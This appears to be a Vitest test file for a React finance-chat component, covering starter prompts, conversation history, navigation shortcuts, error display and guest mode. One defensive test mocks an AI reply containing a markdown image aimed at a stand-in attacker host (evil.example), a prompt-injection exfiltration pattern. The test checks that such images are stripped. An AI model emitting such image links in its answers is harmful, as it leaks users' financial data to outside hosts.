import React from 'react';
import { describe, it, expect, vi, beforeEach } from 'vitest';
import { render, screen, waitFor } from '@testing-library/react';
import userEvent from '@testing-library/user-event';

const { fetchChatStatus, askFinanceChat } = vi.hoisted(() => ({
  fetchChatStatus: vi.fn(),
  askFinanceChat: vi.fn(),
}));

vi.mock('../../services/chatService', () => ({
  fetchChatStatus,
  askFinanceChat,
}));

import { FinanceChat } from '../../components/FinanceChat';

const defaultStatus = {
  configured: true,
  model: 'gpt-5.1',
  expense_count: 42,
  me_expense_count: 30,
  partner_expense_count: 12,
  pending_captures_count: 0,
  connected_owners: ['me', 'partner'] as ('me' | 'partner')[],
};

beforeEach(() => {
  vi.clearAllMocks();
  fetchChatStatus.mockResolvedValue(defaultStatus);
  askFinanceChat.mockResolvedValue({
    reply: 'You spent **€420.50** this month across 8 expenses.',
    tools_used: ['query_spending'],
    data_as_of: '2026-12-01',
    pending_captures_count: 0,
  });
});

describe('FinanceChat', () => {
  it('renders starter prompts and sends a question with markdown answer and tool badges', async () => {
    const user = userEvent.setup();
    render(<FinanceChat isGuest={false} onNavigate={vi.fn()} />);

    expect(screen.getByText('Ask anything about your money.')).toBeInTheDocument();
    expect(
      screen.getByText('Answers use your expenses, net worth, debts and projection.'),
    ).toBeInTheDocument();

    const starter = await screen.findByRole('button', {
      name: 'Where are we overspending?',
    });
    expect(
      screen.getByRole('button', {
        name: "Compare my spending vs my wife's in the last 30 days",
      }),
    ).toBeInTheDocument();
    await user.click(starter);

    expect(askFinanceChat).toHaveBeenCalledWith('Where are we overspending?', []);

    const strongFigure = await screen.findByText('€420.50');
    expect(strongFigure.tagName).toBe('STRONG');
    expect(screen.getByText('query_spending')).toBeInTheDocument();
    expect(screen.getByText('Data as of 2026-12-01')).toBeInTheDocument();
  });

  it('forwards prior conversation turns as history on follow-up questions', async () => {
    const user = userEvent.setup();
    askFinanceChat
      .mockResolvedValueOnce({
        reply: 'Total this month is €420.50.',
        tools_used: ['query_spending'],
        data_as_of: '2026-12-01',
        pending_captures_count: 0,
      })
      .mockResolvedValueOnce({
        reply: 'Me: €250.00, Partner: €170.50.',
        tools_used: ['compare_owners'],
        data_as_of: '2026-12-01',
        pending_captures_count: 0,
      });

    render(<FinanceChat isGuest={false} onNavigate={vi.fn()} />);

    const input = screen.getByLabelText('Ask a question');
    await user.type(input, 'Total spend?{Enter}');
    await screen.findByText('Total this month is €420.50.');

    await user.type(input, 'Split by person?{Enter}');
    await screen.findByText('Me: €250.00, Partner: €170.50.');

    expect(askFinanceChat).toHaveBeenNthCalledWith(2, 'Split by person?', [
      { role: 'user', content: 'Total spend?' },
      { role: 'assistant', content: 'Total this month is €420.50.' },
    ]);
    expect(screen.getByText('compare_owners')).toBeInTheDocument();

    await user.click(screen.getByRole('button', { name: /new chat/i }));
    expect(
      screen.getByRole('button', { name: 'Where are we overspending?' }),
    ).toBeInTheDocument();
  });

  it('shows pending captures and partner connect shortcuts that navigate to the right tabs', async () => {
    const user = userEvent.setup();
    const onNavigate = vi.fn();
    fetchChatStatus.mockResolvedValue({
      ...defaultStatus,
      partner_expense_count: 0,
      pending_captures_count: 3,
      connected_owners: ['me'],
    });

    render(<FinanceChat isGuest={false} onNavigate={onNavigate} />);

    const pendingBtn = await screen.findByRole('button', { name: /3 pending captures/i });
    await user.click(pendingBtn);
    expect(onNavigate).toHaveBeenCalledWith('expenses');

    const partnerBtn = screen.getByRole('button', { name: /connect partner's gmail/i });
    await user.click(partnerBtn);
    expect(onNavigate).toHaveBeenCalledWith('data');
  });

  it('surfaces backend 503 errors cleanly in FormError', async () => {
    const user = userEvent.setup();
    askFinanceChat.mockRejectedValueOnce(new Error('OpenAI chat is unavailable (503)'));

    render(<FinanceChat isGuest={false} onNavigate={vi.fn()} />);

    await user.type(screen.getByLabelText('Ask a question'), 'Net worth?{Enter}');

    expect(await screen.findByRole('alert')).toHaveTextContent(
      'OpenAI chat is unavailable (503)',
    );
  });

  it('explains Google sign-in is required in guest mode and skips backend calls', async () => {
    render(<FinanceChat isGuest={true} onNavigate={vi.fn()} />);

    expect(screen.getByText(/sign in with google required/i)).toBeInTheDocument();
    expect(screen.getByRole('alert')).toHaveTextContent(/signing in with google is required/i);
    expect(screen.queryByLabelText('Ask a question')).not.toBeInTheDocument();

    await waitFor(() => expect(fetchChatStatus).not.toHaveBeenCalled());
  });

  it('blocks markdown images to prevent exfiltration and hardens external links', async () => {
    const user = userEvent.setup();
    askFinanceChat.mockResolvedValueOnce({
      reply:
        'Summary: ![exfil](https://evil.example/p?x=1) and see [details](https://example.com/report).',
      tools_used: ['query_spending'],
      data_as_of: '2026-12-01',
      pending_captures_count: 0,
    });

    const { container } = render(<FinanceChat isGuest={false} onNavigate={vi.fn()} />);

    await user.type(screen.getByLabelText('Ask a question'), 'Show report{Enter}');

    const link = await screen.findByRole('link', { name: 'details' });
    expect(link).toHaveAttribute('target', '_blank');
    expect(link).toHaveAttribute('rel', 'noopener noreferrer');
    expect(container.querySelectorAll('img')).toHaveLength(0);
  });
});
